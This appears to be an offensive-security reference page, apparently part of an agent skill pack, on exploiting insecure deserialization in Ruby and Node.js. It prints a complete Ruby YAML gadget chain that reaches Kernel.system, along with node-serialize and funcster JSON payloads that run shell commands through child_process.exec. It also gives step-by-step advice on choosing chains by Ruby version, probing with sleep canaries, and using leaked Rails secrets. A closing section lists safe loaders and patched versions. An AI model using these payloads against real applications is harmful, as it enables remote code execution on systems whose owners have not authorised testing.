# Insecure Deserialization — Other Languages

The mechanism is always an **unsafe loader** reconstructing attacker bytes plus a **gadget with an auto-firing method** (magic method, callback, `method_missing`-style dispatch). Fingerprint the format (SKILL spine), find the language's unsafe loader and a gadget; fire an OOB canary before RCE.

## Ruby — Marshal / YAML

Signature: Marshal → `04 08` / base64 `BAgK`. Sinks: `Marshal.load()` on attacker data, and
`YAML.load()` / `Psych.load()` (not `YAML.safe_load()`). A **universal RCE gadget** exists per Ruby
version window — hand-typing breaks (order/whitespace-sensitive), so pull the full chain from a
generator; use a timing command (`git_set: sleep 600`) as the OOB/blind canary before `id`.

**Ruby ≤ 2.7.2** — `Gem::Requirement` → `Gem::DependencyList` → `Gem::Source::SpecificFile` executing
via the `loaded_from` property.

**Ruby 2.x–3.x** — `Gem::Installer` / `Gem::SpecFetcher` / `Gem::Requirement` +
`Gem::Package::TarReader` (`Net::BufferedIO`) → `Gem::RequestSet` → `Net::WriteAdapter` →
`Kernel.system`; the command sits in `git_set:`:
```yaml
---
- !ruby/object:Gem::Installer {i: x}
- !ruby/object:Gem::SpecFetcher {i: y}
- !ruby/object:Gem::Requirement
  requirements:
    !ruby/object:Gem::Package::TarReader
    io: &1 !ruby/object:Net::BufferedIO
      io: &1 !ruby/object:Gem::Package::TarReader::Entry {read: 0, header: "abc"}
      debug_output: &1 !ruby/object:Net::WriteAdapter
        socket: &1 !ruby/object:Gem::RequestSet
          sets: !ruby/object:Net::WriteAdapter
            socket: !ruby/module 'Kernel'
            method_id: :system
          git_set: "id"          # ← command (use "sleep 600" as a blind/timing canary first)
        method_id: :resolve
```

## Node.js — node-serialize / funcster / serialize-to-js

Sinks: `unserialize()` on `node-serialize` (≤0.0.4, CVE-2017-5941), and the structurally similar
`serialize-to-js`, `funcster`, `cryo`. Each executes an embedded function during reconstruction; the
trailing `()` forces an IIFE:
```javascript
// node-serialize / serialize-to-js
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',(e,o)=>console.log(o));}()"}
// funcster
{"rce":{"__js_function":"function(){require('child_process').exec('id')}()"}}
```
Grep client-facing source for `require('node-serialize').unserialize(` (or the others) on a
cookie/session value.

## Anything else

Same recipe for less-common stacks (Perl `Storable::thaw`, Kryo/Hessian — `java.md` → marshalsec, typeless `MessagePack`): confirm the loader is the *unsafe* variant, find a gadget with an auto-firing method reachable at load time, validate with an OOB canary first.

## Ruby version windows and safe loaders

The two chains above work only below the Ruby version that patched them: the 2018 `Gem::Requirement` universal Marshal chain and the 2019 YAML variant were patched by Ruby 2.7.2/Rails 6.1; the 2021 chain targeting Ruby 2.x–3.x was patched in 3.1.0; the 2022 "Round Two" chain was patched in 3.2.0. **Identify the Ruby version first** (`X-Powered-By`, `Gemfile.lock`, error pages, `RUBY_VERSION` leak) and choose the chain from a maintained generator instead of retyping: [GitHubSecurityLab/ruby-unsafe-deserialization](https://github.com/GitHubSecurityLab/ruby-unsafe-deserialization) (payloads for Marshal/YAML/JSON/XML per version window, including the 3.4-rc chain).

- **Ruby 3.4**: the published **3.4 universal Marshal gadget chain**, `Gem::SafeMarshal` escape and 3.4-rc gadget abuse code fixed before 3.4.0 final, so **release candidates and old patch levels are the exposed ones**. Ruby 3.4+ production releases are not exposed to those chains, but a live `Marshal.load` on untrusted input is a finding by itself; prove with a canary and report the loader.
- **Safe loaders**: `YAML.safe_load` (explicit `permitted_classes`), Psych 4 / Ruby 3.1+ make `YAML.load` safe by default (it behaves like `safe_load`; `YAML.unsafe_load`/`Psych.unsafe_load` are the sinks). `Marshal.load` has no safe mode. `Gem::SafeMarshal` is not a general-purpose safe loader. `JSON.parse` is safe unless `create_additions: true`/`JSON.load` with `json_class`; `Oj.load` is unsafe in `mode: :object`.
- **Rails**: cookie/session/cache stores: `ActiveSupport::Cache` with Marshal serialisation and a leaked `secret_key_base` give signed-cookie deserialisation (CVE-2019-5420 in 5.2; cookies serializer `:marshal`); check `config.action_dispatch.cookies_serializer` (modern default is `:json`).
- **Blind proof**: timing command (`sleep`) or DNS canary, as stated above; never `id`/shell first.
